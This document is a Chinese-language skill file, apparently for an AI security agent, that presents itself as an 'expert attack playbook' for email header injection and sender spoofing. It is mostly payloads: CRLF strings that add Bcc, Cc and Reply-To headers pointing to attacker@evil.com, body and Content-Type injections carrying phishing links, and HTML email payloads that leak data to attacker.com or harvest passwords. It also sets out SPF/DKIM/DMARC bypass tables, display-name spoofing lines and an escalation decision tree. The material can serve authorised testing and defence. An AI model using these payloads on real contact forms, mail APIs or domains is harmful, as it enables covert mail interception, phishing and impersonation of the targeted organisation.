---
name: email-header-injection
description: >-
  邮件头注入与伪造——测联系表单、邮件 API、密码重置流程，或用可控字段构造 SMTP 消息的功能。
category: web
layer: technique
tags: [technique, web, email, header, injection]
---

# 技能：邮件头注入 —— 专家攻击剧本

> **加载判据**：邮件头注入与认证绕过专家技术。

## 1. SMTP 头注入基础

SMTP 头之间用 CRLF（`\r\n`）分隔。若用户输入未经净化就被放入邮件头，注入 `%0d%0a`（或 `\r\n`）即可添加任意头。

### 注入剖析

```
正常的头构造：
  To: user@example.com\r\n
  Subject: Contact Form\r\n
  From: noreply@target.com\r\n

注入（通过 Subject 字段）：
  Subject: Hello%0d%0aBcc: attacker@evil.com\r\n
  
结果：
  Subject: Hello\r\n
  Bcc: attacker@evil.com\r\n
```

### 可尝试的编码变体

| 编码 | 载荷 |
|---|---|
| URL 编码 | `%0d%0a` |
| 双重 URL 编码 | `%250d%250a` |
| Unicode | `\u000d\u000a` |
| 原始 CRLF | `\r\n`（在原始请求中） |
| 仅 LF | `%0a`（某些 SMTP 服务器接受不带 CR 的 LF） |
| 空字节 + CRLF | `%00%0d%0a` |
## 2. 攻击场景

### 2.1 BCC 注入 —— 静默邮件外传

```
输入字段：email / name / subject
载荷：victim@target.com%0d%0aBcc:attacker@evil.com

效果：攻击者收到通过该表单发送的每封邮件的副本
```

### 2.2 带头堆叠的 CC 注入

```
"From name" 字段中的载荷：
  John%0d%0aCc:attacker@evil.com%0d%0aBcc:spy@evil.com

结果头：
  From: John
  Cc: attacker@evil.com
  Bcc: spy@evil.com
  ...（原始头继续）
```

### 2.3 正文注入 —— 完全控制邮件内容

SMTP 中用空行（`\r\n\r\n`）分隔头与正文：

```
Subject 中的载荷：
  Urgent%0d%0a%0d%0aPlease click: https://evil.com/phish%0d%0a.%0d%0a

结果：
  Subject: Urgent
  
  Please click: https://evil.com/phish
  .
  
（空行终止头，之后所有内容都是正文）
```

### 2.4 用于钓鱼的 Reply-To 操纵

```
From name 中的载荷：
  IT Support%0d%0aReply-To:attacker@evil.com

受害者看到 "IT Support" 作为发件人
回复发往 attacker@evil.com
```

### 2.5 用于 HTML 钓鱼的 Content-Type 注入

```
载荷：
  test%0d%0aContent-Type: text/html%0d%0a%0d%0a<h1>Password Reset</h1><a href="https://evil.com">Click here</a>

覆盖 Content-Type → 在邮件客户端中渲染 HTML
```## 3. 常见易受攻击的模式

### PHP mail()

```php
$to = $_POST['email'];
$subject = $_POST['subject'];
$message = $_POST['message'];
$headers = "From: noreply@target.com";

// 所有参数都可注入：
mail($to, $subject, $message, $headers);

// $to 注入：    victim@x.com%0d%0aCc:attacker@evil.com
// $subject 注入： Hello%0d%0aBcc:attacker@evil.com
// $headers 注入： From: x%0d%0aBcc:attacker@evil.com
```

### Python smtplib

```python
msg = f"From: {user_from}\r\nTo: {user_to}\r\nSubject: {user_subject}\r\n\r\n{body}"
server.sendmail(from_addr, to_addr, msg)
# 若未净化，user_from / user_subject 可注入
```

### Node.js nodemailer

```javascript
let mailOptions = {
    from: req.body.from,      // 可注入
    to: 'admin@target.com',
    subject: req.body.subject, // 可注入
    text: req.body.message
};
transporter.sendMail(mailOptions);
```## 4. SPF / DKIM / DMARC 绕过技术

### 4.1 SPF（发件人策略框架）绕过

SPF 根据 DNS TXT 记录验证 `MAIL FROM` 信封发件人 IP。

| 技术 | 原理 |
|---|---|
| 子域名委派 | 目标有 `include:_spf.google.com`；攻击者用 Google Workspace 以 `anything@mail.target.com` 身份发送 |
| include 链滥用 | `v=spf1 include:third-party.com` —— 若第三方允许广泛发送 |
| DNS 查询上限（10） | SPF 最多允许 10 次 DNS 查询；链超过该限制 → `permerror` → 某些接收方仍接受 |
| `+all` 配置错误 | `v=spf1 +all` 允许任意 IP（罕见但存在） |
| `?all` 或 `~all` | 软失败/中性 → 多数接收方仍投递到收件箱 |
| 无 SPF 记录 | 没有 SPF 的域名 → 任何人都可以该域名身份发送 |

```bash
# 检查 SPF 记录：
dig TXT target.com +short
# 寻找：v=spf1 ...

# 统计 DNS 查询次数（每个 include/a/mx/redirect = 1 次查询）：
# >10 次查询 = permerror = 被绕过
```

### 4.2 DKIM（域名密钥识别邮件）绕过

DKIM 用域名密钥对特定头签名。绕过向量：

| 技术 | 原理 |
|---|---|
| `d=` 与 `From:` 不匹配 | DKIM 用 `d=subdomain.target.com` 签名，但 `From: ceo@target.com` —— DKIM 有效，From 被欺骗 |
| `l=` 标签滥用 | `l=` 限制签名的正文长度；攻击者在已签名部分之后追加内容 |
| 重放攻击 | 捕获有效的 DKIM 签名邮件，修改未签名的头后重发 |
| 缺少 `h=from` | 若 `from` 头不在签名头列表（`h=`）中，From 可被修改 |
| 密钥轮换窗口 | DKIM 密钥轮换期间，旧 selector 可能仍可验证 |

```bash
# 检查 DKIM selector：
dig TXT selector._domainkey.target.com +short
# 常见 selector：google、default、s1、s2、k1、dkim
```

### 4.3 DMARC（基于域名的消息认证）绕过

DMARC 要求 SPF 或 DKIM 与 `From:` 头域名**对齐**。

| 技术 | 原理 |
|---|---|
| 宽松对齐（`aspf=r`） | SPF 对 `sub.target.com` 通过，DMARC 对 `target.com` 接受 |
| 组织域名 | 宽松模式下 `mail.target.com` 与 `target.com` 对齐 |
| 无 DMARC 记录 | 没有 DMARC 的域名 → 无策略强制 |
| `p=none` | 存在 DMARC 但策略为 `none` → 不强制，仅报告 |
| 子域名策略（`sp=none`） | 主域名 `p=reject` 但 `sp=none` → 子域名可被欺骗 |

```bash
# 检查 DMARC：
dig TXT _dmarc.target.com +short
# 寻找：v=DMARC1; p=none/quarantine/reject
```

### 4.4 显示名欺骗（处处有效）

即使 SPF/DKIM/DMARC 配置完美，显示名也不在认证范围内：

```
From: "admin@target.com" <attacker@evil.com>
From: "IT Security Team - target.com" <random@evil.com>
From: "noreply@target.com via Support" <attacker@evil.com>
```

多数邮件客户端在收件箱视图中只显示显示名。移动端尤其脆弱。
## 5. 邮件客户端渲染攻击

### 基于 CSS 的数据外传

```html
<!-- 在 HTML 邮件正文中 -->
<style>
  #secret[value^="a"] { background: url('https://attacker.com/leak?char=a'); }
  #secret[value^="b"] { background: url('https://attacker.com/leak?char=b'); }
</style>
<input id="secret" value="TARGET_VALUE">
```

### 远程图片追踪

```html
<img src="https://attacker.com/track?email=victim@target.com&t=TIMESTAMP" width="1" height="1">
<!-- 隐形像素 —— 确认邮件被打开，泄露 IP 和客户端信息 -->
```

### 表单 action 劫持

```html
<!-- 某些邮件客户端会渲染表单 -->
<form action="https://attacker.com/phish" method="POST">
  <input name="password" type="password" placeholder="Confirm your password">
  <button type="submit">Verify</button>
</form>
```## 6. 联系表单 / 邮件 API 注入

```text
# REST API
POST /api/send-email {"to":"user@target.com\r\nBcc:attacker@evil.com","subject":"Hello","body":"Test"}

# URL 编码表单
name=John&email=victim%40target.com%0d%0aBcc%3aattacker%40evil.com&message=test

# GraphQL
mutation { sendEmail(to:"user@target.com\r\nBcc:attacker@evil.com" subject:"Test" body:"Hello") }
```## 7. 测试方法

```
1. 寻找邮件功能：联系表单、密码重置、邀请/分享、新闻订阅
2. 测试 CRLF：在每个字段注入 test%0d%0aX-Injected:true → 检查收到的邮件头
3. 升级：BCC 注入 → 正文注入 → Content-Type 覆盖
4. 并行：dig TXT target.com（SPF）+ dig TXT _dmarc.target.com（DMARC）
```## 8. 决策树

```
发现邮件发送功能？
│
├── 用户输入进入邮件头？
│   ├── 是 → 测试 CRLF 注入
│   │   ├── 在 Subject/From/To 字段中使用 %0d%0a
│   │   │   ├── 出现额外头 → 已确认
│   │   │   │   ├── 注入 Bcc: → 静默外传
│   │   │   │   ├── 注入正文（空行）→ 内容控制
│   │   │   │   └── 注入 Reply-To: → 重定向回复
│   │   │   │
│   │   │   └── 被过滤？ → 尝试编码变体
│   │   │       ├── %250d%250a（双重编码）
│   │   │       ├── 仅 %0a（不带 CR 的 LF）
│   │   │       └── Unicode \u000d\u000a
│   │   │
│   │   └── 所有编码都被阻断 → 检查 SPF/DKIM/DMARC
│   │
│   └── 否（用户仅在正文中）→ 影响有限
│       └── 检查邮件正文中的 HTML 注入
│           └── 若 HTML 被渲染 → 钓鱼 / CSS 外传
│
├── 想伪造来自目标域名的邮件？
│   ├── 检查 SPF：dig TXT target.com
│   │   ├── 无 SPF / +all / ~all → 可直接伪造
│   │   └── -all → SPF 阻断；检查 DKIM/DMARC
│   │
│   ├── 检查 DMARC：dig TXT _dmarc.target.com
│   │   ├── 无 DMARC / p=none → 伪造邮件可投递
│   │   ├── p=quarantine → 进入垃圾箱但仍投递
│   │   └── p=reject → 被阻断；尝试子域名（sp= 策略）
│   │
│   └── 全部严格 → 只能显示名欺骗
│       └── "admin@target.com" <attacker@evil.com>
│
└── 正在测试密码重置邮件？
    ├── 检查 URL 中的 token → 开放重定向链？
    │   └── 见 ../open-redirect/SKILL.md
    └── 检查 host 头注入 → 密码重置投毒
        └── 见 ../http-host-header-attacks/SKILL.md
```## 9. 快速参考 —— 关键载荷

```text
# 通过 Subject 进行 BCC 注入
Subject: Hello%0d%0aBcc:attacker@evil.com

# 通过 From name 进行正文注入
From: Test%0d%0a%0d%0aClick here: https://evil.com

# Reply-To 劫持
From: Support%0d%0aReply-To:attacker@evil.com

# 完整头堆叠注入
email=victim%40target.com%0d%0aCc%3aspy1%40evil.com%0d%0aBcc%3aspy2%40evil.com

# 显示名欺骗（无需注入）
From: "security@target.com" <attacker@evil.com>
```
